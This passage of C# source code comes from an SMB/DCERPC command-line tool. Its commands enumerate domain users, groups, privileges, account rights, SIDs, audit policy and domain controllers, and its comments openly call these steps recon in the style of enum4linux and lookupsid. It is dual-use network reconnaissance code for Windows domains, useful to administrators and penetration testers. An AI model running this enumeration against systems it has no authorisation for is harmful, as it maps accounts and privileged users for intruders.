                    Console.WriteLine($"  {u.Name}  (RID {u.Rid})");
                }

                break;
            }

            case "computer":
            {
                SamrEnumResult machines = Samr.EnumerateUsers(
                    pipe, dom.Handle, Samr.UserWorkstationTrustAccount | Samr.UserServerTrustAccount);
                Console.WriteLine($"Computers in {accountDomain} ({machines.Entries.Count}):");
                foreach (SamrRidEntry comp in machines.Entries)
                {
                    Console.WriteLine($"  {comp.Name}  (RID {comp.Rid})");
                }

                break;
            }

            case "group" when entryName is not null:
            {
                IReadOnlyList<SamrNameMapping> m = Samr.LookupNames(pipe, dom.Handle, new[] { entryName });
                if (m.Count == 0 || m[0].Rid == 0)
                {
                    Console.Error.WriteLine($"group '{entryName}' not found in {accountDomain}.");
                    break;
                }

                SamrHandleResult gh = Samr.OpenGroup(pipe, dom.Handle, m[0].Rid);
                IReadOnlyList<SamrGroupMembership> members = Samr.GetMembersInGroup(pipe, gh.Handle);
                IReadOnlyList<SamrNameMapping> names = members.Count > 0
                    ? Samr.LookupIds(pipe, dom.Handle, members.Select(x => x.Rid).ToList())
                    : Array.Empty<SamrNameMapping>();
                Console.WriteLine($"Group {entryName} (RID {m[0].Rid}) members ({members.Count}):");
                for (int i = 0; i < members.Count; i++)
                {
                    string nm = i < names.Count ? names[i].Name : string.Empty;
                    Console.WriteLine($"  RID {members[i].Rid,-6} {nm}");
                }

                Samr.CloseHandle(pipe, gh.Handle);
                break;
            }

            case "group":
            {
                SamrEnumResult groups = Samr.EnumerateGroups(pipe, dom.Handle);
                Console.WriteLine($"Groups in {accountDomain} ({groups.Entries.Count}):");
                foreach (SamrRidEntry g in groups.Entries)
                {
                    Console.WriteLine($"  {g.Name}  (RID {g.Rid})");
                }

                break;
            }

            case "localgroup" when entryName is not null:
            {
                IReadOnlyList<SamrNameMapping> m = Samr.LookupNames(pipe, dom.Handle, new[] { entryName });
                if (m.Count == 0 || m[0].Rid == 0)
                {
                    Console.Error.WriteLine($"local group '{entryName}' not found in {accountDomain}.");
                    break;
                }

                SamrHandleResult ah = Samr.OpenAlias(pipe, dom.Handle, m[0].Rid);
                (IReadOnlyList<SamrSid> aliasMembers, _) = Samr.GetMembersInAlias(pipe, ah.Handle);
                Console.WriteLine($"Local group {entryName} (RID {m[0].Rid}) members ({aliasMembers.Count}):");
                foreach (SamrSid member in aliasMembers)
                {
                    Console.WriteLine($"  {member}");
                }

                Samr.CloseHandle(pipe, ah.Handle);
                break;
            }

            case "localgroup":
            {
                SamrEnumResult aliases = Samr.EnumerateAliases(pipe, dom.Handle);
                Console.WriteLine($"Local groups (aliases) in {accountDomain} ({aliases.Entries.Count}):");
                foreach (SamrRidEntry a in aliases.Entries)
                {
                    Console.WriteLine($"  {a.Name}  (RID {a.Rid})");
                }

                break;
            }
        }

        Samr.CloseHandle(pipe, dom.Handle);
        Samr.CloseHandle(pipe, server.Handle);
        pipe.Close();
        client.TreeDisconnect(ipc.TreeId);
        return 0;
    }

    case "rpc-srvinfo":
    {
        // Server info via srvsvc NetrServerGetInfo level 102: the 101 fields plus the server's
        // announce/session tunables (user limit, auto-disconnect, hidden, announce, licenses, path).
        Creds _c = Creds.ResolveOrExit(args, 1, $"usage: {args[0]} <[domain/]user[:password]@host> [port]");
        string host = _c.Host;
        string user = _c.User;
        string password = _c.PasswordOrEmpty;
        string domain = _c.DomainOrEmpty;
        int port = args.Length > _c.NextIndex ? int.Parse(args[_c.NextIndex]) : 445;

        using var client = new Smb2Client();
        client.Connect(host, port);
        client.Negotiate();
        Smb2LoginResult login = client.Login(domain, user, password);
        if (!login.Authenticated)
        {
            Console.Error.WriteLine($"Login failed: {NtStatus.Describe(login.Round2Status)}");
            return 1;
        }

        Smb2TreeConnectResult ipc = client.TreeConnect($@"\\{host}\IPC$");
        DcerpcPipe srvsvc = DcerpcPipe.Open(client, ipc.TreeId, DcerpcInterface.Srvsvc.Pipe);
        srvsvc.Bind(DcerpcInterface.Srvsvc);
        ServerInfo100 server100 = Srvsvc.NetrServerGetInfo100(srvsvc);
        ServerInfo102 server = Srvsvc.NetrServerGetInfo102(srvsvc);
        srvsvc.Close();
        client.TreeDisconnect(ipc.TreeId);

        Console.WriteLine($"srvsvc NetrServerGetInfo(100) for {host}: platform {server100.PlatformId}, name {server100.Name}");
        Console.WriteLine($"srvsvc NetrServerGetInfo(102) for {host}:");
        Console.WriteLine($"  Name:         {server.Name}");
        Console.WriteLine($"  OS version:   {server.VersionMajor}.{server.VersionMinor} (platform {server.PlatformId})");
        Console.WriteLine($"  Server type:  0x{server.Type:x8}");
        Console.WriteLine($"  Comment:      {server.Comment}");
        Console.WriteLine($"  Users (max):  {(server.Users == 0xFFFFFFFF ? "unlimited" : server.Users.ToString())}");
        Console.WriteLine($"  Auto-disc:    {server.Disc}");
        Console.WriteLine($"  Hidden:       {server.Hidden}");
        Console.WriteLine($"  Announce:     {server.Announce} (delta {server.AnnDelta})");
        Console.WriteLine($"  Licenses:     {server.Licenses}");
        Console.WriteLine($"  User path:    {server.UserPath}");
        return 0;
    }

    case "rpc-lsa":
    {
        // Domain recon via lsarpc: open the LSA policy and read the account domain + SID.
        Creds _c = Creds.ResolveOrExit(args, 1, $"usage: {args[0]} <[domain/]user[:password]@host> [port]");
        string host = _c.Host;
        string user = _c.User;
        string password = _c.PasswordOrEmpty;
        string domain = _c.DomainOrEmpty;
        int port = args.Length > _c.NextIndex ? int.Parse(args[_c.NextIndex]) : 445;

        using var client = new Smb2Client();
        client.Connect(host, port);
        client.Negotiate();
        Smb2LoginResult login = client.Login(domain, user, password);
        if (!login.Authenticated)
        {
            Console.Error.WriteLine($"Login failed: {NtStatus.Describe(login.Round2Status)}");
            return 1;
        }

        Smb2TreeConnectResult ipc = client.TreeConnect($@"\\{host}\IPC$");
        DcerpcPipe pipe = DcerpcPipe.Open(client, ipc.TreeId, DcerpcInterface.Lsarpc.Pipe);
        pipe.Bind(DcerpcInterface.Lsarpc);

        ScHandleResult policy = Lsarpc.OpenPolicy2(pipe);
        Console.WriteLine($"LSA policy on {host}:");
        Console.WriteLine($"  OpenPolicy2: {(policy.Success ? "OK" : $"0x{policy.ReturnCode:X8}")}");
        if (policy.Success)
        {
            LsaAccountDomain account = Lsarpc.QueryAccountDomain(pipe, policy.Handle);
            Console.WriteLine($"  Account domain: {account.Name}");
            Console.WriteLine($"  Account SID:    {account.Sid}");

            // Primary domain (QueryInformationPolicy class 3): the domain the host is a member of.
            LsaAccountDomain primary = Lsarpc.QueryPrimaryDomain(pipe, policy.Handle);
            if (primary.Success && !string.IsNullOrEmpty(primary.Name))
            {
                Console.WriteLine($"  Primary domain: {primary.Name}");
                Console.WriteLine($"  Primary SID:    {primary.Sid}");
            }

            // DNS/forest identity (QueryInformationPolicy2 level 12) — only a DC answers.
            try
            {
                LsaDnsDomain dns = Lsarpc.QueryDnsDomain(pipe, policy.Handle);
                if (dns.Success && !string.IsNullOrEmpty(dns.DnsDomainName))
                {
                    Console.WriteLine($"  DNS domain:     {dns.DnsDomainName}");
                    Console.WriteLine($"  DNS forest:     {dns.DnsForestName}");
                    Console.WriteLine($"  Domain GUID:    {dns.DomainGuid}");
                    Console.WriteLine($"  Domain SID:     {dns.Sid}");
                }
            }
            catch (DcerpcFaultException)
            {
                // Not a DC (standalone servers fault on level 12) — account-domain info stands.
            }

            Lsarpc.Close(pipe, policy.Handle);
        }

        pipe.Close();
        client.TreeDisconnect(ipc.TreeId);
        return 0;
    }

    case "rpc-privs":
    {
        // Enumerate the privileges the LSA knows via lsarpc LsarEnumeratePrivileges
        // (the enum4linux privilege-enumeration recon).
        Creds _c = Creds.ResolveOrExit(args, 1, $"usage: {args[0]} <[domain/]user[:password]@host> [port]");
        string host = _c.Host;
        string user = _c.User;
        string password = _c.PasswordOrEmpty;
        string domain = _c.DomainOrEmpty;
        int port = args.Length > _c.NextIndex ? int.Parse(args[_c.NextIndex]) : 445;

        using var client = new Smb2Client();
        client.Connect(host, port);
        client.Negotiate();
        Smb2LoginResult login = client.Login(domain, user, password);
        if (!login.Authenticated)
        {
            Console.Error.WriteLine($"Login failed: {NtStatus.Describe(login.Round2Status)}");
            return 1;
        }

        Smb2TreeConnectResult ipc = client.TreeConnect($@"\\{host}\IPC$");
        DcerpcPipe pipe = DcerpcPipe.Open(client, ipc.TreeId, DcerpcInterface.Lsarpc.Pipe);
        pipe.Bind(DcerpcInterface.Lsarpc);

        ScHandleResult policy = Lsarpc.OpenPolicy2(pipe);
        if (!policy.Success)
        {
            Console.Error.WriteLine($"OpenPolicy2 failed: 0x{policy.ReturnCode:X8}");
            return 1;
        }

        IReadOnlyList<LsaPrivilege> privs = Lsarpc.EnumeratePrivileges(pipe, policy.Handle);
        Lsarpc.Close(pipe, policy.Handle);
        pipe.Close();
        client.TreeDisconnect(ipc.TreeId);

        Console.WriteLine($"LSA privileges on {host} (via LsarEnumeratePrivileges, {privs.Count}):");
        foreach (LsaPrivilege p in privs)
        {
            Console.WriteLine($"  LUID {p.LuidHigh}:{p.LuidLow,-4} {p.Name}");
        }

        return 0;
    }

    case "rpc-auditpol":
    {
        // Read the system audit policy via lsarpc LsarQueryInformationPolicy2
        // (PolicyAuditEventsInformation): is auditing enabled, and the per-category options.
        Creds _c = Creds.ResolveOrExit(args, 1, $"usage: {args[0]} <[domain/]user[:password]@host> [port]");
        string host = _c.Host, user = _c.User, password = _c.PasswordOrEmpty, domain = _c.DomainOrEmpty;
        int port = args.Length > _c.NextIndex ? int.Parse(args[_c.NextIndex]) : 445;

        using var client = new Smb2Client();
        client.Connect(host, port);
        client.Negotiate();
        Smb2LoginResult login = client.Login(domain, user, password);
        if (!login.Authenticated)
        {
            Console.Error.WriteLine($"Login failed: {NtStatus.Describe(login.Round2Status)}");
            return 1;
        }

        Smb2TreeConnectResult ipc = client.TreeConnect($@"\\{host}\IPC$");
        DcerpcPipe pipe = DcerpcPipe.Open(client, ipc.TreeId, DcerpcInterface.Lsarpc.Pipe);
        pipe.Bind(DcerpcInterface.Lsarpc);

        ScHandleResult policy = Lsarpc.OpenPolicy2(pipe);
        if (!policy.Success)
        {
            Console.Error.WriteLine($"OpenPolicy2 failed: 0x{policy.ReturnCode:X8}");
            return 1;
        }

        LsaAuditPolicy audit = Lsarpc.QueryAuditEvents(pipe, policy.Handle);
        Lsarpc.Close(pipe, policy.Handle);
        pipe.Close();
        client.TreeDisconnect(ipc.TreeId);

        if (!audit.Success)
        {
            Console.Error.WriteLine($"QueryInformationPolicy2 failed: 0x{audit.Status:X8}");
            return 1;
        }

        Console.WriteLine($"Audit policy on {host}:");
        Console.WriteLine($"  Auditing enabled   : {audit.AuditingEnabled}");
        Console.WriteLine($"  Audit categories   : {audit.MaximumAuditEventCount}");
        for (int i = 0; i < audit.CategoryOptions.Count; i++)
        {
            Console.WriteLine($"    category {i,2} option: {audit.CategoryOptions[i]}");
        }

        return 0;
    }

    case "rpc-lsarole":
    {
        // Read the LSA server role (primary/backup) via lsarpc LsarQueryInformationPolicy2
        // (PolicyLsaServerRoleInformation).
        Creds _c = Creds.ResolveOrExit(args, 1, $"usage: {args[0]} <[domain/]user[:password]@host> [port]");
        string host = _c.Host, user = _c.User, password = _c.PasswordOrEmpty, domain = _c.DomainOrEmpty;
        int port = args.Length > _c.NextIndex ? int.Parse(args[_c.NextIndex]) : 445;

        using var client = new Smb2Client();
        client.Connect(host, port);
        client.Negotiate();
        Smb2LoginResult login = client.Login(domain, user, password);
        if (!login.Authenticated)
        {
            Console.Error.WriteLine($"Login failed: {NtStatus.Describe(login.Round2Status)}");
            return 1;
        }

        Smb2TreeConnectResult ipc = client.TreeConnect($@"\\{host}\IPC$");
        DcerpcPipe pipe = DcerpcPipe.Open(client, ipc.TreeId, DcerpcInterface.Lsarpc.Pipe);
        pipe.Bind(DcerpcInterface.Lsarpc);

        ScHandleResult policy = Lsarpc.OpenPolicy2(pipe);
        if (!policy.Success)
        {
            Console.Error.WriteLine($"OpenPolicy2 failed: 0x{policy.ReturnCode:X8}");
            return 1;
        }

        (uint role, string roleName, uint status) = Lsarpc.QueryServerRole(pipe, policy.Handle);
        Lsarpc.Close(pipe, policy.Handle);
        pipe.Close();
        client.TreeDisconnect(ipc.TreeId);

        if (status != 0)
        {
            Console.Error.WriteLine($"QueryInformationPolicy2 failed: 0x{status:X8}");
            return 1;
        }

        Console.WriteLine($"LSA server role on {host}: {roleName} ({role})");
        return 0;
    }

    case "rpc-accountrights":
    {
        // List the LSA rights/privileges granted to one account SID via lsarpc
        // LsarEnumerateAccountRights (the "who can do what" recon behind tools that
        // audit SeDebugPrivilege/SeBackupPrivilege holders).
        const string arUsage = "usage: rpc-accountrights <[domain/]user[:password]@host> <sid> [port]   (e.g. LAB/Administrator@127.0.0.1 S-1-5-32-550)";
        Creds _c = Creds.ResolveOrExit(args, 1, arUsage);
        string host = _c.Host, user = _c.User, password = _c.PasswordOrEmpty, domain = _c.DomainOrEmpty;
        int ci = _c.NextIndex;
        if (ci >= args.Length) { Console.Error.WriteLine(arUsage); return 2; }
        string sid = args[ci++];
        int port = args.Length > ci ? int.Parse(args[ci]) : 445;

        using var client = new Smb2Client();
        client.Connect(host, port);
        client.Negotiate();
        Smb2LoginResult login = client.Login(domain, user, password);
        if (!login.Authenticated)
        {
            Console.Error.WriteLine($"Login failed: {NtStatus.Describe(login.Round2Status)}");
            return 1;
        }

        Smb2TreeConnectResult ipc = client.TreeConnect($@"\\{host}\IPC$");
        DcerpcPipe pipe = DcerpcPipe.Open(client, ipc.TreeId, DcerpcInterface.Lsarpc.Pipe);
        pipe.Bind(DcerpcInterface.Lsarpc);

        ScHandleResult policy = Lsarpc.OpenPolicy2(pipe);
        if (!policy.Success)
        {
            Console.Error.WriteLine($"OpenPolicy2 failed: 0x{policy.ReturnCode:X8}");
            return 1;
        }

        LsaAccountRights rights = Lsarpc.EnumerateAccountRights(pipe, policy.Handle, sid);
        Lsarpc.Close(pipe, policy.Handle);
        pipe.Close();
        client.TreeDisconnect(ipc.TreeId);

        if (rights.NotFound)
        {
            Console.WriteLine($"{sid}: no LSA account object (no rights directly assigned).");
            return 0;
        }

        if (!rights.Success)
        {
            Console.Error.WriteLine($"LsarEnumerateAccountRights failed: 0x{rights.Status:X8}");
            return 1;
        }

        Console.WriteLine($"Account rights for {sid} on {host} ({rights.Rights.Count}):");
        foreach (string r in rights.Rights)
        {
            Console.WriteLine($"  {r}");
        }

        return 0;
    }

    case "rpc-rightholders":
    {
        // The reverse of rpc-accountrights: which accounts (SIDs) hold a given privilege or
        // system-access right, via lsarpc LsarEnumerateAccountsWithUserRight. Recon for
        // "who has SeDebugPrivilege / SeBackupPrivilege / SeTcbPrivilege".
        const string rhUsage = "usage: rpc-rightholders <[domain/]user[:password]@host> <right> [port]   (e.g. LAB/Administrator@127.0.0.1 SeDebugPrivilege)";
        Creds _c = Creds.ResolveOrExit(args, 1, rhUsage);
        string host = _c.Host, user = _c.User, password = _c.PasswordOrEmpty, domain = _c.DomainOrEmpty;
        int ci = _c.NextIndex;
        if (ci >= args.Length) { Console.Error.WriteLine(rhUsage); return 2; }
        string right = args[ci++];
        int port = args.Length > ci ? int.Parse(args[ci]) : 445;

        using var client = new Smb2Client();
        client.Connect(host, port);
        client.Negotiate();
        Smb2LoginResult login = client.Login(domain, user, password);
        if (!login.Authenticated)
        {
            Console.Error.WriteLine($"Login failed: {NtStatus.Describe(login.Round2Status)}");
            return 1;
        }

        Smb2TreeConnectResult ipc = client.TreeConnect($@"\\{host}\IPC$");
        DcerpcPipe pipe = DcerpcPipe.Open(client, ipc.TreeId, DcerpcInterface.Lsarpc.Pipe);
        pipe.Bind(DcerpcInterface.Lsarpc);

        ScHandleResult policy = Lsarpc.OpenPolicy2(pipe);
        if (!policy.Success)
        {
            Console.Error.WriteLine($"OpenPolicy2 failed: 0x{policy.ReturnCode:X8}");
            return 1;
        }

        (IReadOnlyList<string> sids, uint status) = Lsarpc.EnumerateAccountsWithUserRight(pipe, policy.Handle, right);
        Lsarpc.Close(pipe, policy.Handle);
        pipe.Close();
        client.TreeDisconnect(ipc.TreeId);

        // STATUS_NO_MORE_ENTRIES (0x8000001A) = no account holds the right.
        if (status == 0x8000001A)
        {
            Console.WriteLine($"No account holds {right} on {host}.");
            return 0;
        }

        if (status != 0)
        {
            Console.Error.WriteLine($"LsarEnumerateAccountsWithUserRight failed: 0x{status:X8}");
            return 1;
        }

        Console.WriteLine($"Accounts holding {right} on {host} ({sids.Count}):");
        foreach (string s in sids)
        {
            Console.WriteLine($"  {s}");
        }

        return 0;
    }

    case "rpc-whoami":
    {
        // lsarpc LsarGetUserName: the principal the target sees us authenticated as — an LSA "whoami"
        // (handy to confirm pass-the-hash/Kerberos identity against what the server resolved).
        const string wiUsage = "usage: rpc-whoami <[domain/]user[:password]@host> [port]";
        Creds _c = Creds.ResolveOrExit(args, 1, wiUsage);
        string host = _c.Host, user = _c.User, password = _c.PasswordOrEmpty, domain = _c.DomainOrEmpty;
        int ci = _c.NextIndex;
        int port = args.Length > ci ? int.Parse(args[ci]) : 445;

        using var client = new Smb2Client();
        client.Connect(host, port);
        client.Negotiate();
        Smb2LoginResult login = client.Login(domain, user, password);
        if (!login.Authenticated)
        {
            Console.Error.WriteLine($"Login failed: {NtStatus.Describe(login.Round2Status)}");
            return 1;
        }

        Smb2TreeConnectResult ipc = client.TreeConnect($@"\\{host}\IPC$");
        DcerpcPipe pipe = DcerpcPipe.Open(client, ipc.TreeId, DcerpcInterface.Lsarpc.Pipe);
        pipe.Bind(DcerpcInterface.Lsarpc);

        (string whoUser, string whoDomain, uint status) = Lsarpc.GetUserName(pipe);
        pipe.Close();
        client.TreeDisconnect(ipc.TreeId);

        if (status != 0)
        {
            Console.Error.WriteLine($"LsarGetUserName failed: 0x{status:X8}");
            return 1;
        }

        string who = string.IsNullOrEmpty(whoDomain) ? whoUser : $"{whoDomain}\\{whoUser}";
        Console.WriteLine($"{host} sees you as: {who}");
        return 0;
    }

    case "rpc-remotetime":
    {
        // srvsvc NetrRemoteTOD: the server's current clock — the clock-skew probe Kerberos tooling runs
        // before an AS/TGS exchange. Read-only recon.
        const string rtUsage = "usage: rpc-remotetime <[domain/]user[:password]@host> [port]";
        Creds _c = Creds.ResolveOrExit(args, 1, rtUsage);
        string host = _c.Host, user = _c.User, password = _c.PasswordOrEmpty, domain = _c.DomainOrEmpty;
        int ci = _c.NextIndex;
        int port = args.Length > ci ? int.Parse(args[ci]) : 445;

        using var client = new Smb2Client();
        client.Connect(host, port);
        client.Negotiate();
        Smb2LoginResult login = client.Login(domain, user, password);
        if (!login.Authenticated)
        {
            Console.Error.WriteLine($"Login failed: {NtStatus.Describe(login.Round2Status)}");
            return 1;
        }

        Smb2TreeConnectResult ipc = client.TreeConnect($@"\\{host}\IPC$");
        DcerpcPipe pipe = DcerpcPipe.Open(client, ipc.TreeId, DcerpcInterface.Srvsvc.Pipe);
        pipe.Bind(DcerpcInterface.Srvsvc);

        (RemoteTimeOfDay? tod, uint status) = Srvsvc.NetrRemoteTOD(pipe);
        pipe.Close();
        client.TreeDisconnect(ipc.TreeId);

        if (status != 0 || tod is null)
        {
            Console.Error.WriteLine($"NetrRemoteTOD failed: 0x{status:X8}");
            return 1;
        }

        Console.WriteLine($"Remote time on {host} (UTC): {tod.Year:D4}-{tod.Month:D2}-{tod.Day:D2} {tod.Hours:D2}:{tod.Minutes:D2}:{tod.Seconds:D2}");
        Console.WriteLine($"  elapsed since epoch: {tod.ElapsedSeconds}s   timezone: {tod.TimezoneMinutes} min west of UTC   weekday: {tod.Weekday}");
        return 0;
    }

    case "rpc-dclocator":
    {
        // nltest-style DC locator via MS-NRPC DsrGetDcNameEx over the \netlogon pipe: resolve a domain
        // to its DC name/address, site and forest. Read-only domain recon.
        const string dlUsage = "usage: rpc-dclocator <[domain/]user[:password]@host> <domain-fqdn> [account] [port]   (e.g. LAB/Administrator@127.0.0.1 lab.local)";
        Creds _c = Creds.ResolveOrExit(args, 1, dlUsage);
        string host = _c.Host, user = _c.User, password = _c.PasswordOrEmpty, domain = _c.DomainOrEmpty;
        int ci = _c.NextIndex;
        if (ci >= args.Length) { Console.Error.WriteLine(dlUsage); return 2; }
        string targetDomain = args[ci++];
        // Optional account triggers the account-aware DsrGetDcNameEx2 (opnum 34); a bare numeric
        // next arg is the port, not an account.
        string? account = (ci < args.Length && !int.TryParse(args[ci], out _)) ? args[ci++] : null;
        int port = args.Length > ci ? int.Parse(args[ci]) : 445;

        using var client = new Smb2Client();
        client.Connect(host, port);
        client.Negotiate();
        Smb2LoginResult login = client.Login(domain, user, password);
        if (!login.Authenticated)
        {
            Console.Error.WriteLine($"Login failed: {NtStatus.Describe(login.Round2Status)}");
            return 1;
        }

        Smb2TreeConnectResult ipc = client.TreeConnect($@"\\{host}\IPC$");
        DcerpcPipe pipe = DcerpcPipe.Open(client, ipc.TreeId, DcerpcInterface.Netlogon.Pipe);
        pipe.Bind(DcerpcInterface.Netlogon);

        (DomainControllerInfo? info, uint status) = account is null
            ? Nrpc.GetDcNameEx(pipe, targetDomain)
            : Nrpc.GetDcNameEx2(pipe, targetDomain, account);
        pipe.Close();
        client.TreeDisconnect(ipc.TreeId);

        string method = account is null ? "DsrGetDcNameEx" : "DsrGetDcNameEx2";
        if (status != 0 || info is null)
        {
            Console.Error.WriteLine($"{method} failed: 0x{status:X8}");
            return 1;
        }

        Console.WriteLine($"DC locator for {targetDomain}{(account is null ? "" : $" (account {account})")} via {host} [{method}]:");
        Console.WriteLine($"  DC name    : {info.DomainControllerName}");
        Console.WriteLine($"  DC address : {info.DomainControllerAddress}");
        Console.WriteLine($"  Domain     : {info.DomainName}");
        Console.WriteLine($"  Forest     : {info.DnsForestName}");
        Console.WriteLine($"  DC site    : {info.DcSiteName}");
        Console.WriteLine($"  Client site: {info.ClientSiteName}");
        Console.WriteLine($"  Flags      : 0x{info.Flags:X8}");
        return 0;
    }

    case "rpc-privlookup":
    {
        // Resolve a privilege name <-> its LUID via lsarpc LsarLookupPrivilegeValue (opnum 31)
        // and LsarLookupPrivilegeName (opnum 32). Pass a name (e.g. SeDebugPrivilege) to get the
        // LUID and confirm with the reverse lookup; pass a number to resolve a LUID to its name.
        const string plUsage = "usage: rpc-privlookup <[domain/]user[:password]@host> <privilege-name|luid> [port]   (e.g. LAB/Administrator@127.0.0.1 SeDebugPrivilege)";
        Creds _c = Creds.ResolveOrExit(args, 1, plUsage);
        string host = _c.Host, user = _c.User, password = _c.PasswordOrEmpty, domain = _c.DomainOrEmpty;
        int ci = _c.NextIndex;
        if (ci >= args.Length) { Console.Error.WriteLine(plUsage); return 2; }
        string target = args[ci++];
        int port = args.Length > ci ? int.Parse(args[ci]) : 445;

        using var client = new Smb2Client();
        client.Connect(host, port);
        client.Negotiate();
        Smb2LoginResult login = client.Login(domain, user, password);
        if (!login.Authenticated)
        {
            Console.Error.WriteLine($"Login failed: {NtStatus.Describe(login.Round2Status)}");
            return 1;
        }

        Smb2TreeConnectResult ipc = client.TreeConnect($@"\\{host}\IPC$");
        DcerpcPipe pipe = DcerpcPipe.Open(client, ipc.TreeId, DcerpcInterface.Lsarpc.Pipe);
        pipe.Bind(DcerpcInterface.Lsarpc);

        ScHandleResult policy = Lsarpc.OpenPolicy2(pipe);
        if (!policy.Success)
        {
            Console.Error.WriteLine($"OpenPolicy2 failed: 0x{policy.ReturnCode:X8}");
            return 1;
        }

        int exit = 0;
        if (uint.TryParse(target, out uint luidLow))
        {
            // LUID -> name
            (string name, uint status) = Lsarpc.LookupPrivilegeName(pipe, policy.Handle, luidLow, 0);
            if (status == 0)
            {
                Console.WriteLine($"LUID {luidLow} -> {name}");
            }
            else
            {
                Console.Error.WriteLine($"LookupPrivilegeName(LUID {luidLow}) failed: 0x{status:X8}");
                exit = 1;
            }
        }
        else
        {
            // name -> LUID, then confirm with the reverse lookup
            (uint low, int high, uint status) = Lsarpc.LookupPrivilegeValue(pipe, policy.Handle, target);
            if (status == 0)
            {
                Console.WriteLine($"{target} -> LUID {high}:{low}");
                (string back, uint rstatus) = Lsarpc.LookupPrivilegeName(pipe, policy.Handle, low, high);
                if (rstatus == 0)
                {
                    Console.WriteLine($"  reverse: LUID {high}:{low} -> {back}");
                }
                (string display, _, uint dstatus) = Lsarpc.LookupPrivilegeDisplayName(pipe, policy.Handle, target);
                if (dstatus == 0 && !string.IsNullOrEmpty(display))
                {
                    Console.WriteLine($"  display: \"{display}\"");
                }
            }
            else
            {
                Console.Error.WriteLine($"LookupPrivilegeValue({target}) failed: 0x{status:X8}");
                exit = 1;
            }
        }

        Lsarpc.Close(pipe, policy.Handle);
        pipe.Close();
        client.TreeDisconnect(ipc.TreeId);
        return exit;
    }

    case "rpc-lookupsid":
    {
        // SID->name recon via lsat LsarLookupSids (the lookupsid behavior).
        Creds _c = Creds.ResolveOrExit(args, 1, $"usage: {args[0]} <[domain/]user[:password]@host> [port]");
        string host = _c.Host;
        string user = _c.User;
        string password = _c.PasswordOrEmpty;
        string domain = _c.DomainOrEmpty;
        int port = args.Length > _c.NextIndex ? int.Parse(args[_c.NextIndex]) : 445;

        using var client = new Smb2Client();
        client.Connect(host, port);
        client.Negotiate();
        Smb2LoginResult login = client.Login(domain, user, password);
        if (!login.Authenticated)
        {
            Console.Error.WriteLine($"Login failed: {NtStatus.Describe(login.Round2Status)}");
            return 1;
        }

        Smb2TreeConnectResult ipc = client.TreeConnect($@"\\{host}\IPC$");
        DcerpcPipe pipe = DcerpcPipe.Open(client, ipc.TreeId, DcerpcInterface.Lsarpc.Pipe);
        pipe.Bind(DcerpcInterface.Lsarpc);

        ScHandleResult policy = Lsarpc.OpenPolicy2(pipe);
        LsaAccountDomain account = Lsarpc.QueryAccountDomain(pipe, policy.Handle);

        // Well-known SIDs plus a few account-domain RIDs (classic lookupsid recon).
        var sids = new List<string> { "S-1-5-32-544", "S-1-5-32-545", "S-1-1-0", "S-1-5-18" };
        if (!string.IsNullOrEmpty(account.Sid))
        {
            foreach (int rid in new[] { 500, 501, 512, 513 })
            {
                sids.Add($"{account.Sid}-{rid}");
            }
        }

        IReadOnlyList<LsaResolvedSid> resolved = Lsat.LookupSids(pipe, policy.Handle, sids);
        Lsarpc.Close(pipe, policy.Handle);
        pipe.Close();
        client.TreeDisconnect(ipc.TreeId);

        Console.WriteLine($"SID lookups on {host} (account domain {account.Name} = {account.Sid}):");
        foreach (LsaResolvedSid r in resolved)
        {
            bool ok = r.Use != SidNameUse.Unknown && r.Use != SidNameUse.Invalid && !string.IsNullOrEmpty(r.Name);
            string label = ok ? $"{r.Display} ({r.Use})" : "(unresolved)";
            Console.WriteLine($"  {r.InputSid,-48} {label}");
        }

        return 0;
    }

    case "rpc-lookupsid2":
    {
        // SID->name recon via lsat LsarLookupSids2 (opnum 57) — the variant modern Windows
        // clients use (adds LookupOptions + ClientRevision; EX translated-name records).
        Creds _c = Creds.ResolveOrExit(args, 1, $"usage: {args[0]} <[domain/]user[:password]@host> [port]");
        string host = _c.Host;
        string user = _c.User;
        string password = _c.PasswordOrEmpty;
        string domain = _c.DomainOrEmpty;
        int port = args.Length > _c.NextIndex ? int.Parse(args[_c.NextIndex]) : 445;

        using var client = new Smb2Client();
        client.Connect(host, port);
        client.Negotiate();
        Smb2LoginResult login = client.Login(domain, user, password);
        if (!login.Authenticated)
        {
            Console.Error.WriteLine($"Login failed: {NtStatus.Describe(login.Round2Status)}");
            return 1;
        }

        Smb2TreeConnectResult ipc = client.TreeConnect($@"\\{host}\IPC$");
        DcerpcPipe pipe = DcerpcPipe.Open(client, ipc.TreeId, DcerpcInterface.Lsarpc.Pipe);
        pipe.Bind(DcerpcInterface.Lsarpc);

        ScHandleResult policy = Lsarpc.OpenPolicy2(pipe);
        LsaAccountDomain account = Lsarpc.QueryAccountDomain(pipe, policy.Handle);

        var sids = new List<string> { "S-1-5-32-544", "S-1-5-32-545", "S-1-1-0", "S-1-5-18" };
        if (!string.IsNullOrEmpty(account.Sid))
        {
            foreach (int rid in new[] { 500, 501, 512, 513 })
            {
                sids.Add($"{account.Sid}-{rid}");
            }
        }

        IReadOnlyList<LsaResolvedSid> resolved = Lsat.LookupSids2(pipe, policy.Handle, sids);
        Lsarpc.Close(pipe, policy.Handle);
        pipe.Close();
        client.TreeDisconnect(ipc.TreeId);

        Console.WriteLine($"SID lookups (LookupSids2) on {host} (account domain {account.Name} = {account.Sid}):");
        foreach (LsaResolvedSid r in resolved)
        {
            bool ok = r.Use != SidNameUse.Unknown && r.Use != SidNameUse.Invalid && !string.IsNullOrEmpty(r.Name);
            string label = ok ? $"{r.Display} ({r.Use})" : "(unresolved)";
            Console.WriteLine($"  {r.InputSid,-48} {label}");
        }

        return 0;
    }

    case "rpc-changepw":
    {
        // changepasswd.py (SAMR / NetUserChangePassword path): a user changes their OWN password
        // over SAMR via SamrUnicodeChangePasswordUser2 — proving the old password, no admin rights.
        // Benign (normal password change). Authenticates the SMB session with the old password.
        const string cpUsage = "usage: rpc-changepw <[domain/]user[:oldpassword]@host> <newpassword> [port]";
        Creds _c = Creds.ResolveOrExit(args, 1, cpUsage);
        string host = _c.Host, user = _c.User, oldPassword = _c.PasswordOrEmpty, domain = _c.DomainOrEmpty;
        int ci = _c.NextIndex;
        if (ci >= args.Length) { Console.Error.WriteLine(cpUsage); return 2; }
        string newPassword = args[ci++];
        int port = args.Length > ci ? int.Parse(args[ci]) : 445;

        using var client = new Smb2Client();
        client.Connect(host, port);
        client.Negotiate();
        Smb2LoginResult login = client.Login(domain, user, oldPassword);
        if (!login.Authenticated)
        {
            Console.Error.WriteLine($"Login failed: {NtStatus.Describe(login.Round2Status)}");
            return 1;
        }

